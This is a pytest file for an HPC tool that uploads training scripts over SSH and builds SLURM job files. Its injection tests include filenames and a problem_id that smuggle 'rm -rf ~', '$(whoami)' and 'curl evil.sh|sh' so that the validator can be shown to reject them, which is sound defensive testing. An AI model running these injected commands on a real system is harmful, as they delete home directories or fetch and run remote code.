"""Tests for src/tools/training_code_hpc.py.

generate_training_slurm uploads a candidate training file over SSH and writes a
SLURM wrapper locally. The SSH side is mocked (patching the connection factory,
mirroring test_hpc.py); the SLURM-building side is real, so the tests assert the
uploaded path and the generated script's command. `monkeypatch.chdir(tmp_path)`
keeps the written `outputs/` SLURM file inside the temp dir.
"""

from __future__ import annotations

from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest

from src.tools.training_code_hpc import generate_training_slurm

_CANDIDATE = "print('a stand-in for a filled-in training script')\n"


def _write_candidate(tmp_path: Path, name: str = "cgan_cnn_2d_candidate.py") -> Path:
    path = tmp_path / name
    path.write_text(_CANDIDATE)
    return path


@pytest.fixture
def mock_conn():
    conn = MagicMock()
    conn.run_command.return_value = ""
    return conn


@pytest.mark.unit
def test_generate_training_slurm_uploads_and_writes_slurm(
    tmp_path, monkeypatch, mock_conn
):
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ):
        result = generate_training_slurm.invoke(
            {
                "script_path": str(candidate),
                "seed": 3,
                "n_epochs": 5,
                "host_alias": "euler",
            }
        )

    assert result["success"] is True
    assert result["algorithm"] == "cgan_cnn_2d_candidate"
    assert result["remote_script"] == "$HOME/training_scripts/cgan_cnn_2d_candidate.py"

    # The candidate was uploaded to the remote scripts dir.
    mock_conn.run_command.assert_called_once_with("mkdir -p ~/training_scripts")
    mock_conn.put_file.assert_called_once_with(
        str(candidate), "~/training_scripts/cgan_cnn_2d_candidate.py"
    )

    # The SLURM file was written locally and runs the uploaded file with the
    # mandatory tracking/save flags and the requested seed/epochs.
    slurm_path = Path(result["slurm_file"])
    assert slurm_path.exists()
    assert slurm_path.parent == Path("outputs")
    body = slurm_path.read_text()
    assert "$HOME/training_scripts/cgan_cnn_2d_candidate.py" in body
    assert "--track" in body
    assert "--save-model" in body
    assert "--seed 3" in body
    assert "--n-epochs 5" in body
    assert '--problem-id "beams2d"' in body
    # The run executes from an isolated per-(algo, seed) dir, overriding the
    # cd $HOME/EngiOpt the shared builder emits, so relative outputs don't
    # pollute the clone or collide across seeds.
    assert "engiai_training/cgan_cnn_2d_candidate_seed3" in body
    assert "cd ${SCRATCH:-$HOME}/engiai_training/cgan_cnn_2d_candidate_seed3" in body


@pytest.mark.unit
def test_generate_training_slurm_algorithm_derived_from_filename(
    tmp_path, monkeypatch, mock_conn
):
    """The algorithm name is the filename stem -- it drives the wandb artifact."""
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path, name="my_run_v2.py")

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ):
        result = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["algorithm"] == "my_run_v2"
    # Default epochs (200) flow into the command when not overridden.
    assert "--n-epochs 200" in result["command"]
    assert Path(result["slurm_file"]).name == "train_my_run_v2_beams2d_seed1.slurm"


@pytest.mark.unit
def test_generate_training_slurm_build_failure_does_not_upload(
    tmp_path, monkeypatch, mock_conn
):
    """SLURM build happens before the upload -- a build failure strands nothing.

    The pure SLURM-generation runs first, so if it fails the candidate was never
    uploaded (no orphaned remote file to clean up or re-upload).
    """
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    with (
        patch(
            "src.tools.training_code_hpc._build_slurm_script",
            side_effect=RuntimeError("slurm build boom"),
        ),
        patch(
            "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
        ),
        pytest.raises(RuntimeError, match="slurm build boom"),
    ):
        generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    mock_conn.put_file.assert_not_called()


@pytest.mark.unit
@pytest.mark.parametrize(
    "bad_name",
    ["evil; rm -rf ~.py", "my model.py", "x.py;curl evil.sh|sh", "$(whoami).py"],
)
def test_generate_training_slurm_rejects_unsafe_filename(
    tmp_path, monkeypatch, mock_conn, bad_name
):
    """A filename with spaces/shell metacharacters is rejected before any upload.

    The filename is interpolated into the bash command sbatch runs, so an unsafe
    one could break or hijack it. Reject it -- and never connect/upload.
    """
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path, name=bad_name)

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ) as factory:
        result = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["success"] is False
    assert "Unsafe training script filename" in result["error"]
    # Rejected before touching the cluster.
    factory.assert_not_called()
    mock_conn.put_file.assert_not_called()


@pytest.mark.unit
def test_generate_training_slurm_rejects_unsafe_problem_id(
    tmp_path, monkeypatch, mock_conn
):
    """A problem_id with shell metacharacters is rejected before any upload."""
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=mock_conn
    ) as factory:
        result = generate_training_slurm.invoke(
            {
                "script_path": str(candidate),
                "problem_id": 'beams2d"; rm -rf ~; "',
                "host_alias": "euler",
            }
        )

    assert result["success"] is False
    assert "Unsafe problem_id" in result["error"]
    factory.assert_not_called()
    mock_conn.put_file.assert_not_called()


@pytest.mark.unit
def test_generate_training_slurm_missing_file(tmp_path):
    result = generate_training_slurm.invoke(
        {"script_path": str(tmp_path / "nope.py"), "host_alias": "euler"}
    )
    assert result["success"] is False
    assert "not found" in result["error"]


@pytest.mark.unit
def test_generate_training_slurm_upload_failure_is_structured(tmp_path, monkeypatch):
    """An SSH/upload error returns a structured failure, not a crash."""
    monkeypatch.chdir(tmp_path)
    candidate = _write_candidate(tmp_path)

    failing = MagicMock()
    failing.run_command.side_effect = RuntimeError("ssh unreachable")

    with patch(
        "src.tools.training_code_hpc.create_hpc_connection", return_value=failing
    ):
        result = generate_training_slurm.invoke(
            {"script_path": str(candidate), "host_alias": "euler"}
        )

    assert result["success"] is False
    assert "Failed to upload" in result["error"]
    assert result["host_alias"] == "euler"
    # outputs/ is created only after a successful upload, so on failure it is
    # never written. tmp_path is fresh per test, so this is hermetic.
    assert not (tmp_path / "outputs").exists()
